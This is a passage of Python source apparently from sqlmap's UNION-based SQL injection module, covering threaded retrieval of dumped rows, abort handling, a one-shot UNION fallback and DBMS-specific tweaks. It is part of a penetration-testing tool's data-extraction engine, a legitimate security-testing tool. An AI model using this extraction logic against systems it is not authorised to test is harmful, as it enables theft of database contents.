                                    _ = ','.join("'%s'" % _ for _ in (flattenValue(arrayizeValue(items)) if not isinstance(items, six.string_types) else [items]))
                                    status = "[%s] [INFO] %s: %s" % (time.strftime("%X"), "resumed" if threadData.resumed else "retrieved", _ if kb.safeCharEncode else safecharencode(_))

                                    if len(status) > width and not conf.noTruncate:
                                        status = "%s..." % status[:width - 3]

                                    dataToStdout("%s\n" % status)

                            else:
                                warnMsg = "some of the entries are going to be missing, because they "
                                warnMsg += "could not be retrieved%s" % (" (e.g. because of switch '--no-cast' and NULL values)" if conf.noCast else ". You are advised to retrieve fewer columns at once (option '-C')" if dump else "")
                                singleTimeWarnMessage(warnMsg)

                                if not kb.dumpTable and threadData.shared.counter >= MAX_FAILED_ROWS and not threadData.shared.buffered and not threadData.shared.value:
                                    break

                    runThreads(numThreads, unionThread)

                    if conf.verbose == 1:
                        clearConsoleLine(True)

                except KeyboardInterrupt:
                    abortedFlag = True

                    warnMsg = "user aborted during enumeration. sqlmap "
                    warnMsg += "will display partial output"
                    logger.warning(warnMsg)

                finally:
                    for _ in (() if abortedFlag and conf.api and kb.dumpTable else sorted(threadData.shared.buffered)):  # Note: next page of rows continues after the last retrieved one, hence there must be no gaps
                        if _[1] not in (None, [[]]):
                            threadData.shared.value.extend(arrayizeValue(_[1]))
                    value = threadData.shared.value
                    kb.suppressResumeInfo = False

    if not value and not abortedFlag:
        if Backend.isDbms(DBMS.MSSQL):
            expression = stripOrderBy(expression)  # Note: can't be used inside of a (non-limited) UNION

        kb.respTruncated = False
        output = _oneShotUnionUse(expression, unpack, limited)
        value = parseUnionPage(output)

        if Backend.isDbms(DBMS.ACCESS) and kb.respTruncated and not conf.forcePartial:
            debugMsg = "some of the entries were trimmed. Switching to partial mode"
            logger.debug(debugMsg)

            pushValue(conf.forcePartial)
            conf.forcePartial = True
            try:
                value = unionUse(origExpr, unpack, dump) or value
            finally:
                conf.forcePartial = popValue()
        else:
            _resumeInfo(value)

    duration = calculateDeltaSeconds(start)

    if not kb.bruteMode:
        debugMsg = "performed %d quer%s in %.2f seconds" % (kb.counters[PAYLOAD.TECHNIQUE.UNION], 'y' if kb.counters[PAYLOAD.TECHNIQUE.UNION] == 1 else "ies", duration)
        logger.debug(debugMsg)

    return value
